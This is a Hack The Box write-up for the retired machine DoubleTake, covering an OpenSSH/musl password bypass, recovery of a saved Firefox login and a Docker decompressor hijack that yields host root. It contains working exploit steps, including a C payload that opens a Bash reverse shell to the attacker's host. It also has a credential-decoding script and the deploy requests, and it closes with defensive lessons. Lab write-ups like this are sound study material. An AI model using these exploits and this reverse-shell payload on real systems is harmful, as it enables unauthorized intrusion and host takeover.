---
title: "Hack The Box — DoubleTake"
summary: "DoubleTake chains a musl/OpenSSH password bypass, a saved Firefox login, and Docker decompressor hijacking to escape a container and gain host root."
platform: "Hack The Box"
contentType: "machine"
publicationPolicy: "retired"
difficulty: "Easy"
os: "Linux"
solvedAt: 2026-12-21
publishedAt: 2026-12-21T22:50:00+02:00
tags:
  - openssh
  - authentication-bypass
  - credential-recovery
  - docker
  - container-escape
  - privilege-escalation
tools:
  - Nmap
  - SSH
  - Python
  - curl
  - GCC
  - tar
  - Netcat
cves:
  - CVE-2026-123158
  - CVE-2026-41567
htbUrl: "https://app.hackthebox.com/machines/DoubleTake"
cover: "/images/writeups/hackthebox/machines/doubletake/cover.png"
coverAlt: "DoubleTake SSH themed artwork with red lettering inside a green ring"
featured: false
draft: false
---

> This write-up covers an authorized Hack The Box lab. The [DoubleTake machine page](https://app.hackthebox.com/machines/DoubleTake) displays **Writeups Available** and an **Official Writeup**; HTB states that write-ups unlock after retirement. Flag values, personal addresses, and unrelated secrets are omitted. External advisories and walkthroughs helped verify the two CVE mechanics and the deploy request; the commands and outcome below were validated in this run.

## Executive summary

DoubleTake exposes an Alpine container over SSH and an HTTP Basic Auth protected AI agent application called Zentara. A musl/OpenSSH authentication bypass grants access as the password-locked `alpine` account. Its Firefox profile contains an unencrypted saved login. Decoding it yields a password that works for `bob` over SSH and for Zentara over HTTP. The web application's deploy endpoint forwards archives to Docker. An uncompressed tar upload to `/` replaces the container's `/usr/bin/xz`; a subsequent xz-compressed upload makes vulnerable Docker 29.5.0 execute that replacement with daemon privileges. The payload changes its root directory to the host filesystem and returns a host-root shell.

## Target information

| Item | Value |
| --- | --- |
| Target | DoubleTake |
| Platform | Hack The Box |
| Difficulty | Easy |
| Operating system | Linux, with Alpine in the exposed container |
| Publication policy | Retired; official write-up available on the [machine page](https://app.hackthebox.com/machines/DoubleTake) |
| Main path | SSH bypass → `alpine` → Firefox login → `bob` → deploy archive → Docker daemon → host root |

Start a retired DoubleTake instance and connect your Kali system to the HTB VPN. The target and VPN addresses can change, so set them for your own session:

```bash
TARGET="YOUR_DOUBLETAKE_IP"
LHOST=$(ip -4 -o addr show tun0 | awk '{print $4}' | cut -d/ -f1)
printf 'Target: %s\nVPN address: %s\n' "$TARGET" "$LHOST"
```

## Enumeration

### Scan TCP services

The full-port scan found only SSH and HTTP:

```bash
nmap "$TARGET" -T5 -sVC -p-
```

```text
22/tcp open  ssh   OpenSSH 10.6 (protocol 2.0)
80/tcp open  http  nginx 1.24.0 (Ubuntu)
| http-auth: HTTP/1.1 401 UNAUTHORIZED
|_  Basic realm=Zentara
```

The `401` response blocks unauthenticated browsing, while SSH offers an initial test path. The Nmap banner alone does not establish the server's C library or PAM configuration. The machine's Alpine container and its behavior during the login test confirm the relevant conditions.

### Identify the SSH weakness

[CVE-2026-123158](https://www.alpinelinux.org/posts/2026-11-05-openssh-password-authentication-bypass/) affects specific OpenSSH builds using musl without PAM. An account with `*` in its shadow password field should reject password logins. For an input longer than 256 bytes, musl's `crypt()` can instead return `*` as an error indicator. On the vulnerable path, `sshd` compares that error string with the stored field and accepts a match. The [OpenSSH 10.6p2 release](https://www.openssh.org/releasenotes.html#10.6p2) includes a workaround.

## Initial access

### Authenticate as `alpine`

Generate a 300-byte string on Kali and copy the output:

```bash
python3 -c 'print("A" * 300)'
ssh -o PubkeyAuthentication=no \
  -o PreferredAuthentications=password \
  "alpine@$TARGET"
```

At the **first** password prompt, submit a throwaway value. After `Permission denied, please try again`, paste the 300 `A` characters at the **second** prompt in the *same SSH connection*. This two-prompt behavior was observed in this run and is documented in [independent reproduction testing](https://www.stepsecurity.io/blog/cve-2026-123158-sshhole-openssh-musl-password-bypass). A successful login displays Alpine's welcome message:

```sh
id
pwd
```

```text
uid=1000(alpine) gid=1000(alpine) groups=1000(alpine)
/home/alpine
```

The shell hostname was a container ID, which matters later: this access is inside a Docker container, not yet on the Linux host.

### Recover the Firefox login

Look for the saved login database in `alpine`'s home directory:

```sh
find ~/.mozilla/firefox -type f \( -name 'logins.json' -o -name 'profiles.ini' \) -print
```

```text
/home/alpine/.mozilla/firefox/profiles.ini
/home/alpine/.mozilla/firefox/zentara.default/logins.json
```

The login entry names the Zentara realm and has `encType: 0`. Its username and password fields are Base64-encoded rather than protected with Firefox's usual NSS encryption. Decode the values **inside your own lab shell**:

```sh
python3 - <<'PY'
import base64
import json
from pathlib import Path

path = Path.home() / '.mozilla/firefox/zentara.default/logins.json'
entry = json.loads(path.read_text())['logins'][0]
for key in ('encryptedUsername', 'encryptedPassword'):
    print(f'{key}: {base64.b64decode(entry[key]).decode()}')
PY
```

Record the recovered values privately. On Kali, set `WEB_USER` and `WEB_PASS` to those values for the remaining commands:

```bash
WEB_USER='RECOVERED_USERNAME'
read -rs -p 'Recovered password: ' WEB_PASS; echo
```

The password works for the local `bob` account as well as Zentara:

```bash
ssh "${WEB_USER}@${TARGET}"
```

```sh
whoami
ls ~
```

```text
bob
user.txt
```

Read `user.txt` in the lab and submit it to HTB; do not put its value in public notes. Reusing the same credential against port 80 also passes the Zentara Basic Auth prompt. Its `/status` route reports Docker 29.5.0:

```bash
curl -sS -u "$WEB_USER:$WEB_PASS" "http://$TARGET/status"
```

## Privilege escalation

### Understand the two required operations

The deploy endpoint accepts a multipart `archive` and a target `workspace`. The first request extracts a **plain tar** with `workspace=/`, allowing the archive member `usr/bin/xz` to overwrite `/usr/bin/xz` in the container. The second request uploads a **real xz-compressed tar**. In [CVE-2026-41567](https://github.com/moby/moby/security/advisories/GHSA-x86f-5xw2-fm2r), Docker Engine versions before 29.5.1 can resolve the external decompression executable from the container's filesystem and then execute it with the daemon's host privileges.

The first request supplies a controlled executable; the second makes the daemon run it. A normal uncompressed archive would not trigger the vulnerable decompression path.

### Build a static replacement for `xz`

From a working directory on Kali, create this small C program. Check that `LHOST` is your current HTB VPN address before using the here-document:

```bash
printf 'Callback address: %s\n' "$LHOST"
cat > xz.c <<EOF
#include <sys/mount.h>
#include <unistd.h>
#include <stdio.h>

int main(void) {
    (void)mount("proc", "/proc", "proc", 0, NULL);
    if (chroot("/proc/1/root") != 0 || chdir("/") != 0) {
        perror("host root");
        return 1;
    }
    execl("/bin/bash", "bash", "-c",
          "bash -i >& /dev/tcp/${LHOST}/4444 0>&1", (char *)NULL);
    perror("bash");
    return 1;
}
EOF

gcc -static -O2 -o xz xz.c
file xz
```

Static linking removes the payload's dependence on shared libraries at execution time. When the Docker daemon executes it, the program mounts `proc`, uses `/proc/1/root` to enter the host's root filesystem, and starts a Bash reverse shell toward Kali. In this lab the listener will use port `4444`.

### Plant the executable with a plain tar

Store the binary at the archive member path `usr/bin/xz`, then confirm the tar contents:

```bash
mkdir -p pkg/usr/bin
install -m 755 xz pkg/usr/bin/xz
tar -C pkg -cf plant.tar usr/bin/xz
tar -tf plant.tar
```

```text
usr/bin/xz
```

Send the uncompressed archive to the deploy endpoint with the filesystem root as the destination:

```bash
curl -sS -u "$WEB_USER:$WEB_PASS" \
  -F 'archive=@plant.tar' -F 'workspace=/' \
  "http://$TARGET/deploy"
```

The response reported `status: success`. From the `bob` SSH session, `ls -l /usr/bin/xz` showed that the file's size and owner had changed to the uploaded payload. That confirms the container-side overwrite before triggering the Docker bug.

### Trigger the daemon and verify the host shell

Build an xz-compressed archive on **Kali**, where the legitimate `xz` is still available:

```bash
printf 'trigger\n' > trigger.txt
tar -cJf trigger.tar.xz trigger.txt
file trigger.tar.xz
```

Start a listener in a second Kali terminal:

```bash
nc -lvnp 4444
```

With that listener active, upload the compressed archive from the first Kali terminal:

```bash
curl -sS -u "$WEB_USER:$WEB_PASS" \
  -F 'archive=@trigger.tar.xz' -F 'workspace=/workspace' \
  "http://$TARGET/deploy"
```

The listener received the shell. The upload request may remain open while the payload's shell is connected. Verify the execution context there:

```sh
id
hostname
pwd
ls -l /root/root.txt
```

The prompt changed from the container hostname to `root@doubletake`, and `/root/root.txt` was accessible. That distinguishes host root from merely becoming root inside the container. Read and submit the flag in the HTB lab; keep its value out of the write-up.

## What did not work

- The first `sshpass` run stopped at the unknown SSH host-key prompt. After accepting the key, a later `sshpass` run still stopped after the first rejected password. The bypass needed a second password submission within one SSH connection, so an interactive `ssh` session worked.
- Browsing port 80 before recovering the Firefox login returned `401` with the `Zentara` Basic Auth realm. The credential found in the container supplied the productive route to the web application.

## Attack path

1. Scan all TCP ports and identify OpenSSH on 22 plus a Basic Auth protected Zentara application on 80.
2. Use the musl/OpenSSH 300-byte password condition on the second prompt to enter the Alpine container as `alpine`.
3. Decode the saved Firefox login and authenticate as `bob` over SSH and HTTP.
4. Confirm Docker 29.5.0, then upload a plain tar to replace the container's `/usr/bin/xz` through `/deploy` with `workspace=/`.
5. Upload an xz-compressed tar so the Docker daemon executes the planted binary as host root; verify the host shell.

## Lessons learned

- An SSH version banner is a lead, not proof of exploitability. The library, PAM mode, account state, and observed second-prompt behavior establish this particular authentication failure.
- A browser login with `encType: 0` offers no meaningful password protection. Reusing that password across SSH and a web application turns a container foothold into broader access.
- The deploy feature's root workspace selection permits a sensitive executable overwrite. Docker's decompressor lookup then crosses the container-to-host trust boundary. Both operations are needed for this route.
- Defenders should use fixed OpenSSH and Docker packages, disable SSH password authentication when unnecessary, protect stored credentials, constrain archive extraction destinations, and monitor unexpected decompressor execution by `dockerd`.

## References

- [Hack The Box DoubleTake machine page](https://app.hackthebox.com/machines/DoubleTake) and [HTB publication rules](https://help.hackthebox.com/en/articles/5188925-streaming-writeups-walkthrough-guidelines).
- [Alpine Linux advisory for the OpenSSH password bypass](https://www.alpinelinux.org/posts/2026-11-05-openssh-password-authentication-bypass/) and [OpenSSH 10.6p2 release notes](https://www.openssh.org/releasenotes.html#10.6p2).
- [StepSecurity reproduction of the first-failure, second-attempt behavior](https://www.stepsecurity.io/blog/cve-2026-123158-sshhole-openssh-musl-password-bypass).
- [Moby advisory GHSA-x86f-5xw2-fm2r / CVE-2026-41567](https://github.com/moby/moby/security/advisories/GHSA-x86f-5xw2-fm2r).
- [DoubleTake walkthrough used to cross-check the deploy fields and archive sequence](https://projectnullbyte.com/article/hack-the-box-doubletake-walkthrough).
